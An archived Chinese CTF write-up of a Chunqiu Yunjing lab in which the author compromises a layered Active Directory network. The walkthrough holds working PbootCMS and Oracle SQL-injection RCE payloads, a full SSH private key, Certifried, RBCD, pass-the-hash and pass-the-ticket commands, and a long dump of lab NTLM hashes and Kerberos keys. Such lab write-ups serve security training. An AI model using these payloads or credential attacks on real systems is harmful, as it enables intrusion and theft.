---
title: 春秋云镜-无间计划
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2025/05/26/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-%E6%97%A0%E9%97%B4%E8%AE%A1%E5%88%92
published_at: '2025-05-26'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- rbcd
- oracle
- exchange
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:5796cc1b255d92c36b15bfc8c9fad71a892cf9ac3a77cd92b96892be56b13b0a
---

> **原文标题**：春秋云镜-无间计划
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2025/05/26/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-%E6%97%A0%E9%97%B4%E8%AE%A1%E5%88%92>
> **发布日期**：2025-05-26 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

渗透

给了两个ip

39.99.149.38

39.99.136.220

一个是数据库

```powershell
39.99.149.38:80 open
39.99.149.38:22 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://39.99.149.38       code:200 len:481    title:Search UserInfo
```

一个是PbootCMS

```powershell
39.99.136.220:80 open
39.99.136.220:22 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://39.99.136.220      code:200 len:19781  title:PbootCMS-永久开源免费的PHP企业网站开发建设管理系统
[+] PocScan http://39.99.136.220/www.zip poc-yaml-backup-file
[+] PocScan http://39.99.136.220 poc-yaml-pbootcms-database-file-download
[+] PocScan http://39.99.136.220 poc-yaml-phpstudy-nginx-wrong-resolve php
```

## 一层网卡

### flag1（PbootCMS

发现是1.3.5版本的PbootCMS，[找个NDAY打一下](https://guokeya.github.io/post/WscncUrcS/)

![image-20250521101913940](./images/01.webp)

```http
GET /?film=}{pboot{user:password}:if(("sy\x73\x74em")("whoami"));//)}xxx{/pboot{user:password}:if} HTTP/1.1
Host: 39.99.136.220
Accept-Encoding: gzip, deflate
Cache-Control: max-age=0
Cookie: lg=cn; PbootSystem=33r8roeqc5rr0ccqdpubd5pbgi
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36 Edg/136.0.0.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
```

然后直接vshell上线了。

![image-20250521102438452](./images/02.webp)

flag{Php_Waf_so_insteresting!}

### flag2（oracle数据库

oracle数据库

```
1. 创建JAVA Source
admin' and (select dbms_xmlquery.newcontext('declare PRAGMA AUTONOMOUS_TRANSACTION;begin execute immediate ''create or replace and compile java source named "LinxUtil" as import java.io.*; public class LinxUtil extends Object {public static String runCMD(String args) {try{BufferedReader myReader= new BufferedReader(new InputStreamReader( Runtime.getRuntime().exec(args).getInputStream() ) ); String stemp,str="";while ((stemp = myReader.readLine()) != null) str +=stemp+"\n";myReader.close();return str;} catch (Exception e){return e.toString();}}}'';commit;end;') from dual)>1 --

2.提权
admin' AND (SELECT dbms_xmlquery.newcontext('declare PRAGMA AUTONOMOUS_TRANSACTION; begin execute immediate '' begin sys.dbms_cdc_publish.create_change_set('''' a'''',''''a'''',''''a''''''''||TEST.pwn()||''''''''a'''',''''Y'''',s ysdate,sysdate);end;''; commit; end;') from dual)>1--

3.创建函数
admin' and (select dbms_xmlquery.newcontext('declare PRAGMA AUTONOMOUS_TRANSACTION;begin execute immediate ''create or replace function LINXRUNCMD(p_cmd in varchar2) return varchar2 as language java name ''''LinxUtil.runCMD(java.lang.String) return String''''; '';commit;end;') from dual)>1--

4.查询创建的函数
admin' union select null,(select object_name from all_objects where object_name ='LINXRUNCMD' and rownum=1),null from dual--

5.查询java source
admin' union select null,(select object_name from all_objects where object_name ='LinxUtil'),null from dual--

6.命令执行
admin' union select null,(select LINXRUNCMD('whoami') from dual),null from dual--
```

函数创建成功

![image-20250521105132245](./images/03.webp)

是system权限，直接读flag，或者rdp上去。（我没成功过

flag{Do_you_kown_oracle_rce?}（这里有一点要注意，这个oracle是站库分离的，所以这个shell其实是oracle机器的shell而不是外网服务器的shell

### flag3（172.23.4.12/172.24.7.16

> ./admin_linux_x64 -lport 9999
>
> ./agent_linux_x64 -rhost IP -rport PORT

内网探测

```bash
(icmp) Target 172.23.4.19     is alive
(icmp) Target 172.23.4.32     is alive
(icmp) Target 172.23.4.12     is alive
(icmp) Target 172.23.4.51     is alive
[*] Icmp alive hosts len is: 4
172.23.4.51:1521 open
172.23.4.51:445 open
172.23.4.12:445 open
172.23.4.51:139 open
172.23.4.12:139 open
172.23.4.51:135 open
172.23.4.12:135 open
172.23.4.19:80 open
172.23.4.32:80 open
172.23.4.32:22 open
172.23.4.19:22 open
[*] alive ports len is: 11
start vulscan
[*] NetInfo
[*]172.23.4.51
   [->]iZo5dw1a7des02Z
   [->]172.23.4.51
[*] WebTitle http://172.23.4.19        code:200 len:481    title:Search UserInfo
[*] NetInfo
[*]172.23.4.12
   [->]IZMN9U6ZO3VTRNZ
   [->]172.23.4.12
   [->]172.24.7.16
[*] NetBios 172.23.4.12     PENTEST\IZMN9U6ZO3VTRNZ
[*] WebTitle http://172.23.4.32        code:200 len:19779  title:PbootCMS-永久开源免费的PHP企业网站开发建设管理系统
[*] NetBios 172.23.4.51     WORKGROUP\IZO5DW1A7DES02Z
[+] PocScan http://172.23.4.32/www.zip poc-yaml-backup-file
[+] PocScan http://172.23.4.32 poc-yaml-pbootcms-database-file-download
[+] PocScan http://172.23.4.32 poc-yaml-phpstudy-nginx-wrong-resolve php
```

先总结一下吧

> 172.23.4.19 oracle站点
> 172.23.4.32 PbootCMS（已拿下）
> 172.23.4.12 PENTEST\IZMN9U6ZO3VTRNZ
> 172.23.4.51 oracle数据库（已拿下）

cms机器不需要提权,oracle机器，写一个账号进去拿到一个账号密码

```
username: [email protected]
password：Admin3gv83
```

做一个密码喷洒

```bash
proxychains -q crackmapexec smb 172.23.4.0/24 -u usera -p Admin3gv83 -d pentest.me 2>/dev/null
```

![image-20250523140712409](./images/04.webp)

发现能登录172.23.4.12，用这个账号登录上去：PENTEST\usera:Admin3gv83。桌面上有flag.txt

![image-20250523141002336](./images/05.webp)

flag{not_write_password_in_txt}

### flag4（oracle站点

发现usera目录下有一个.ssh，里面存了私钥，再看knowsn_hosts可以知道可能可以利用这个私钥登录172.23.4.19，并且发现这有第二个网段

![image-20250523141310413](./images/06.webp)

```cmd
-----BEGIN OPENSSH PRIVATE KEY-----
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
-----END OPENSSH PRIVATE KEY-----
```

直接连接就好了

```bash
vim yunjingkey
chmod 600 yunjingkey
proxychains -q ssh -i yunjingkey 172.23.4.19
```

![image-20250523142314102](./images/07.webp)

flag{id_rsa_so_useful!}

## 二层网卡

### flag5（DC，172.24.7.3

现在第一个网卡的四个机器都打完了，重新回到我们的172.23.4.12，这是一个双网卡的机器

![image-20250523141612512](./images/08.webp)

先扫一下第二张网卡

```powershell
172.24.7.16:445 open
172.24.7.3:135 open
172.24.7.48:445 open
172.24.7.43:445 open
172.24.7.5:445 open
172.24.7.3:445 open
172.24.7.16:135 open
172.24.7.43:139 open
172.24.7.48:139 open
172.24.7.3:139 open
172.24.7.5:139 open
172.24.7.16:139 open
172.24.7.48:135 open
172.24.7.43:135 open
172.24.7.5:135 open
172.24.7.23:80 open
172.24.7.3:80 open
172.24.7.27:22 open
172.24.7.23:22 open
172.24.7.5:88 open
172.24.7.3:88 open
172.24.7.27:8091 open
172.24.7.23:8060 open
172.24.7.27:8090 open
172.24.7.23:9094 open
[*] NetBios 172.24.7.48     PENTEST\IZAYSXE6VCUHB4Z
[*] NetInfo
[*]172.24.7.3
   [->]DC
   [->]172.25.12.9
   [->]172.24.7.3
[*] NetBios 172.24.7.43     PENTEST\IZMN9U6ZO3VTRPZ
[*] NetInfo
[*]172.24.7.48
   [->]IZAYSXE6VCUHB4Z
   [->]172.24.7.48
[*] NetInfo
[*]172.24.7.43
   [->]IZMN9U6ZO3VTRPZ
   [->]172.24.7.43
   [->]172.26.8.12
[*] NetInfo
[*]172.24.7.5
   [->]DCadmin
   [->]172.25.12.7
   [->]172.24.7.5
[*] WebTitle http://172.24.7.23:8060   code:404 len:555    title:404 Not Found
[*] NetBios 172.24.7.3      [+] DC:DC.pentest.me                 Windows Server 2016 Standard 14393
[*] NetBios 172.24.7.5      [+] DC:DCadmin.pen.me                Windows Server 2016 Standard 14393
[*] OsInfo 172.24.7.5    (Windows Server 2016 Standard 14393)
[*] OsInfo 172.24.7.3    (Windows Server 2016 Standard 14393)
[*] NetInfo
[*]172.24.7.16
   [->]IZMN9U6ZO3VTRNZ
   [->]172.23.4.12
   [->]172.24.7.16
[*] WebTitle http://172.24.7.23        code:302 len:98     title:None 跳转url: http://172.24.7.23/users/sign_in
[*] WebTitle http://172.24.7.27:8091   code:204 len:0      title:None
[*] WebTitle http://172.24.7.27:8090   code:302 len:0      title:None 跳转url: http://172.24.7.27:8090/login.action?os_destination=%2Findex.action&permissionViolation=true
[*] WebTitle http://172.24.7.3         code:200 len:703    title:IIS Windows Server
[*] WebTitle http://172.24.7.23/users/sign_in code:200 len:30152  title:Sign in · GitLab
[+] PocScan http://172.24.7.3 poc-yaml-active-directory-certsrv-detect
[+] InfoScan http://172.24.7.27:8090/login.action?os_destination=%2Findex.action&permissionViolation=true [ATLASSIAN-Confluence]
```

小结一下

> 172.24.7.16 IZMN9U6ZO3VTRNZ.pentest.me（已拿下）
> 172.24.7.3 DC.pentest.me
> 172.24.7.5 DCadmin.pen.me（另一个域控
> 172.24.7.23
> 172.24.7.27
> 172.24.7.43 IZMN9U6ZO3VTRPZ.pentest.me
> 172.24.7.48 IZAYSXE6VCUHB4Z.pentest.me

发现又是poc-yaml-active-directory-certsrv-detect，尝试过后使用[CVE-2022-26923](https://www.hackthebox.com/blog/cve-2022-26923-certifried-explained)成功了。

先做一下二层代理

> listen 9999
>
> agent -rhost 172.23.4.32 -rport 9999

![image-20250523143745539](./images/09.webp)

创建机器账号

```bash
proxychains4 -q certipy-ad account create -u [email protected] -p Admin3gv83 -dc-ip 172.24.7.3 -user citrus -pass '123@#ABC' -dns 'DC.pentest.me'
```

![image-20250523144834424](./images/10.webp)

申请机器证书（超时的话就再执行一遍

```bash
proxychains -q certipy-ad req -u '[email protected]' -p '123@#ABC' -ca 'pentest-DC-CA'  -dc-ip 172.24.7.3 -template 'Machine' -debug
```

![image-20250523145050393](./images/11.webp)

依旧dump域管哈希

proxychains -q certipy-ad auth -pfx dc.pfx -dc-ip 172.24.7.3

这次竟然成功了，我以为又会失败。

![image-20250523145211798](./images/12.webp)

然后用这个哈希来dump管理员的哈希（这一步没成功的话就把dc加到hosts里面

```bash
proxychains -q impacket-secretsdump '[email protected]@DC.pentest.me' -hashes :d39b575a612813527824b31d819d52a3
```

![image-20250523152928812](./images/13.webp)

或者选择将证书配置到域控的RBCD，再拿银票据打PTT了

通过[passthecert.py](https://github.com/lefayjey/PentestTools/blob/master/windows/passthecert.py)将证书配置到域控的RBCD

```bash
certipy-ad cert -pfx dc.pfx -nokey -out dc.crt
certipy-ad cert -pfx dc.pfx -nocert -out dc.key
```

配置rbcd

```bash
proxychains -q python3 passthecert.py -action write_rbcd -crt dc.crt -key dc.key -domain DC.pentest.me -dc-ip 172.24.7.3 -delegate-to 'dc$' -delegate-from 'citrus$'
```

![image-20250523151323921](./images/14.webp)

申请一张cifs服务的ST

```bash
proxychains -q impacket-getST pentest.me/'citrus$':'123@#ABC' -spn cifs/DC.pentest.me -impersonate Administrator -dc-ip 172.24.7.3
```

![image-20250523151957275](./images/15.webp)

导入环境变量

```bash
export KRB5CCNAME=Administrator@[email protected]
```

PTT

```bash
proxychains -q python psexec.py pentest.me/[email protected] -k -no-pass -target-ip 172.24.7.3 -codec gbk
```

![image-20250523152415515](./images/16.webp)

flag{congratulations_get_DC!}

### flag6（172.24.7.43/172.26.8.12

直接PTH

```bash
proxychains -q impacket-smbexec  -hashes :5d0f79eaf7a6c0ad70bcfce6522d2da1 pentest.me/[email protected] -codec gbk
```

![image-20250523153928435](./images/17.png)

flag{Rdp_sooooooo_cool}

这里也提供一个PTTdump哈希的方法

```bash
proxychains python3 secretsdump.py -k -no-pass [email protected] -dc-ip 172.24.7.3
```

### flag7（172.24.7.48

PTH

```bash
proxychains -q impacket-smbexec  -hashes :5d0f79eaf7a6c0ad70bcfce6522d2da1 pentest.me/[email protected] -codec gbk
```

![image-20250523154102563](./images/18.webp)

flag{relay_is_so_dangerous}

### flag8（DCadmin,172.24.7.5/172.25.12.7

```bash
proxychains -q impacket-smbexec  -hashes :5d0f79eaf7a6c0ad70bcfce6522d2da1 pentest.me/[email protected] -codec gbk
```

这不对吧，这玩意不是另一个域控吗，这也能PTH，不懂

![image-20250523154618682](./images/19.webp)

flag{Sid_history_is_sooooo_helpful}

## 三层网卡

### flag9（172.25.12.29

现在第二张网卡都打完了，在DCadmin上还有张网卡，继续扫内网，搭代理

![image-20250523154917006](./images/20.webp)

再用administrator的哈希来secretsdump一下（这一步巨慢

```bash
proxychains -q python3.13 secretsdump.py pentest.me/[email protected] -hashes :5d0f79eaf7a6c0ad70bcfce6522d2da1 -dc-ip 172.24.7.5
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0x54028728cd0f6f79afa4896f1d07ea85
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:5c339cf871da141b43386b232f2466d0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
PEN\DCadmin$:aes256-cts-hmac-sha1-96:49ed032bcd0d0cb051383f3231a62695593353d0506d000f54a8461550e8500f
PEN\DCadmin$:aes128-cts-hmac-sha1-96:162e2fd3510b3dadf1d9eef7e5fa36b1
PEN\DCadmin$:des-cbc-md5:b32668d5941c6431
PEN\DCadmin$:plain_password_hex:9c504a47f882dd5a441a7251adb926c6ffe82295b68a19e01e0a1856c0cb7b0b0d3954740ce356640985525f416a65dfa13f958e637a8fc6fd3ea6f2066d3072fa8b4dd6d493d2be60ab47ad9adc5bc7f12252ff215d6005b3f696d74084da6e002c48f9bcd348714498e97070db43bd81cfb1040e6ceb50d551fe5cd823d989d3ebfd34dba8c5ce3c548e270ed0608fdfd48679ccb1c7d0cd60bb894600e3ae15266892222f562e22e53cc17d96ee1727e2697b804e0292a1aa438fc9a8cb8eaab23df69a701db22080d6d40161c0ef337ac38e1eed9834e29d8f6c01ba450f1765d18b2f7bfa5b30a37b14a2072ead
PEN\DCadmin$:aad3b435b51404eeaad3b435b51404ee:8f08cdfaef300d051593a48ee6fbbbc5:::
[*] DPAPI_SYSTEM
dpapi_machinekey:0x8357c8f566f861b6eb62818ba431abf9ae7956ed
dpapi_userkey:0x7010dda34979af5b3b2b081aeccd6966a0b296da
[*] NL$KM
 0000   9D 83 14 71 4B 67 2E 66  8B 36 79 E5 74 94 DF CE   ...qKg.f.6y.t...
 0010   F8 0F 28 EC 6A 7A 89 28  4F F7 D1 07 B7 9A B8 6E   ..(.jz.(O......n
 0020   14 76 A6 CC 5E 52 A4 86  86 55 3A C1 37 51 5D 87   .v..^R...U:.7Q].
 0030   3D 33 6E A7 45 EE 79 E8  89 60 CC A6 AA 98 58 EE   =3n.E.y..`....X.
NL$KM:9d8314714b672e668b3679e57494dfcef80f28ec6a7a89284ff7d107b79ab86e1476a6cc5e52a48686553ac137515d873d336ea745ee79e88960cca6aa9858ee
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
pen.me\Administrator:500:aad3b435b51404eeaad3b435b51404ee:0f91138ef5392b87416ed41cb6e810b7:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6d72190307a2b763c222714e0eebc339:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\$431000-9LF00TRKAIIC:1124:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\SM_21baf503acf944adb:1125:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\SM_86d7f51fac504d10b:1126:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\SM_5499dba5058d4735b:1127:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\SM_4969a77b2f01469cb:1128:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\SM_3c7e4e650fe944fbb:1129:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\SM_823df2fc495d43cc8:1130:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\SM_24646eb63333484e8:1131:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\SM_de5632833a404141a:1132:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\SM_3f73ae625e834c9a8:1133:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
pen.me\HealthMailbox7e80c8e:1135:aad3b435b51404eeaad3b435b51404ee:8f08861460b0c52d534c3b62ed4c5bfa:::
pen.me\HealthMailboxeda7e80:1136:aad3b435b51404eeaad3b435b51404ee:8909955538e0f56bab0a2fa7f0cc61dd:::
pen.me\HealthMailbox285895e:1137:aad3b435b51404eeaad3b435b51404ee:511c807cd8e59b000bc312255543e5fd:::
pen.me\HealthMailbox51cfeb1:1138:aad3b435b51404eeaad3b435b51404ee:f305168ff895e29d3745888c6a793002:::
pen.me\HealthMailboxc4b8425:1139:aad3b435b51404eeaad3b435b51404ee:18e23133d26cdb9739e242d8bbc34809:::
pen.me\HealthMailbox528d2e1:1140:aad3b435b51404eeaad3b435b51404ee:e4a755e4a52824dff8fbc0bdc407f72b:::
pen.me\HealthMailboxc5e00fd:1141:aad3b435b51404eeaad3b435b51404ee:08333ec70b3f1f6a0d1d72d96e3d04b6:::
pen.me\HealthMailboxee2d866:1142:aad3b435b51404eeaad3b435b51404ee:ef20a63fe85c29209f1e248370968513:::
pen.me\HealthMailbox190d1f5:1143:aad3b435b51404eeaad3b435b51404ee:bbac9374b2dda3615fbfc262489839ab:::
pen.me\HealthMailbox45dde9b:1144:aad3b435b51404eeaad3b435b51404ee:dcb96076b068d0a73b2e1adbd23a1bd2:::
pen.me\HealthMailboxbb65e08:1145:aad3b435b51404eeaad3b435b51404ee:f3839bb82cf1c86713244f7e72623607:::
pen.me\userd:1146:aad3b435b51404eeaad3b435b51404ee:b8e52066381b9c3d08d8661a0c0d5a72:::
pen.me\exchange:1148:aad3b435b51404eeaad3b435b51404ee:21a43bd74a20a330ef77a4e7bd179d8c:::
fffffilm:1150:aad3b435b51404eeaad3b435b51404ee:ad123012e39b20a80ebe424bff56e1b4:::
DCADMIN$:1000:aad3b435b51404eeaad3b435b51404ee:8f08cdfaef300d051593a48ee6fbbbc5:::
IZ1TUCEKFDPCEMZ$:1104:aad3b435b51404eeaad3b435b51404ee:cdb7464079c335ed60cba670ff92a316:::
IZ88QYK8Y8Y3VXZ$:1147:aad3b435b51404eeaad3b435b51404ee:ab534674faebfe2a22f49b0b3cfe2e20:::
PENTEST$:1149:aad3b435b51404eeaad3b435b51404ee:76a8097ecde98c39bde85bbc63dcb7d6:::
[*] Kerberos keys grabbed
pen.me\Administrator:aes256-cts-hmac-sha1-96:aa003d0f53e6c5a8dd28e22b4e6b87340151d230f223f8e156c333bb59c65644
pen.me\Administrator:aes128-cts-hmac-sha1-96:dc24b2b0b854a4decd23582da613919e
pen.me\Administrator:des-cbc-md5:e368d962bacbe097
krbtgt:aes256-cts-hmac-sha1-96:3a72075a3affbc661707a01cf93dcd845ed669978279ff7af2173543a5bd5b7a
krbtgt:aes128-cts-hmac-sha1-96:77fd505df070d3422cd1a19108420d8b
krbtgt:des-cbc-md5:1cfd7fe69498c48f
pen.me\HealthMailbox7e80c8e:aes256-cts-hmac-sha1-96:99ce344bcded750eb316d9855f77df94470e94a3232d1cd9be25bb57c81a2686
pen.me\HealthMailbox7e80c8e:aes128-cts-hmac-sha1-96:15825bd25d717a9ca440f6236337bf58
pen.me\HealthMailbox7e80c8e:des-cbc-md5:6e8f98bff8310219
pen.me\HealthMailboxeda7e80:aes256-cts-hmac-sha1-96:0cb3f6120c5c75694fab18936c2f6daf5a6b91500d81e7cee66c5625dda399ce
pen.me\HealthMailboxeda7e80:aes128-cts-hmac-sha1-96:000f9d87c0eb7edec69500264117e4c6
pen.me\HealthMailboxeda7e80:des-cbc-md5:1308e9f87a5d3b86
pen.me\HealthMailbox285895e:aes256-cts-hmac-sha1-96:ca046e53700796fb14d1e6ac6be9b731749db13155ebaa9fc8bf849ec2a741a6
pen.me\HealthMailbox285895e:aes128-cts-hmac-sha1-96:e21f515b3a570a2d7a34fc07a395d5eb
pen.me\HealthMailbox285895e:des-cbc-md5:57c801673ed0bfd9
pen.me\HealthMailbox51cfeb1:aes256-cts-hmac-sha1-96:44b6bbb662ae92da5efc1c89374b36715ff30ec7573c02b008754661d3a2d0f8
pen.me\HealthMailbox51cfeb1:aes128-cts-hmac-sha1-96:b95a8c3c49a94ff83da78e2b45592f97
pen.me\HealthMailbox51cfeb1:des-cbc-md5:e367548ca2e6e58c
pen.me\HealthMailboxc4b8425:aes256-cts-hmac-sha1-96:bc5465a163df0842aa0626b16144a8e518cbebfa2dc2a3154d26c41c8e4ac53c
pen.me\HealthMailboxc4b8425:aes128-cts-hmac-sha1-96:4108c2df675446b290742916b3b9ec32
pen.me\HealthMailboxc4b8425:des-cbc-md5:61b031f194f2c1dc
pen.me\HealthMailbox528d2e1:aes256-cts-hmac-sha1-96:3726249220638dccab3ea5c39bd5bd2f41cb21a24e3679d5f72f64a4f4ac81a5
pen.me\HealthMailbox528d2e1:aes128-cts-hmac-sha1-96:5e79c4d2f9ec7d72aca8cbe84f73d0f9
pen.me\HealthMailbox528d2e1:des-cbc-md5:8370d352f2169b4f
pen.me\HealthMailboxc5e00fd:aes256-cts-hmac-sha1-96:bd7b3c2a7d0379ed713252195380ee07612cb1727ff2eb1921898ba265e5a7cc
pen.me\HealthMailboxc5e00fd:aes128-cts-hmac-sha1-96:d3b39c0815d4b99e6c9bdcf384214d10
pen.me\HealthMailboxc5e00fd:des-cbc-md5:3eaedaea9b4cdfc1
pen.me\HealthMailboxee2d866:aes256-cts-hmac-sha1-96:f8102e19d48a7c029c6c95ffe70e801386c9e2719dee3c935c3c27d78ba1b4c6
pen.me\HealthMailboxee2d866:aes128-cts-hmac-sha1-96:ffe40245591c77b6421734360c4ff665
pen.me\HealthMailboxee2d866:des-cbc-md5:022649d6c2d979ab
pen.me\HealthMailbox190d1f5:aes256-cts-hmac-sha1-96:ad9e44a57f30926c0f68a38151b2bcf09d54945d09867a7a1824a475a90712f4
pen.me\HealthMailbox190d1f5:aes128-cts-hmac-sha1-96:06988d81ef1af625370abee3885d9e71
pen.me\HealthMailbox190d1f5:des-cbc-md5:1394a81661fddf04
pen.me\HealthMailbox45dde9b:aes256-cts-hmac-sha1-96:7428e94c5b087cb520e2d653c79c3a06f0d4f3d041a5f6a3678f145df40ed692
pen.me\HealthMailbox45dde9b:aes128-cts-hmac-sha1-96:f5be9c837cedac4b1b856e4c3da44bff
pen.me\HealthMailbox45dde9b:des-cbc-md5:adabeca7e6a71a8c
pen.me\HealthMailboxbb65e08:aes256-cts-hmac-sha1-96:6db909d2c5457125a4cd0720408cc6057919c89f20afedd18dcacbeb72ab9f98
pen.me\HealthMailboxbb65e08:aes128-cts-hmac-sha1-96:13ae7b3b85d8374cb7ecf705ea5609c6
pen.me\HealthMailboxbb65e08:des-cbc-md5:8fa7fbe9645df11c
pen.me\userd:aes256-cts-hmac-sha1-96:516fcce3511871af4239e3cfd61f23fbb3ae2cbe2d3417b080f2cdd72d03ce3d
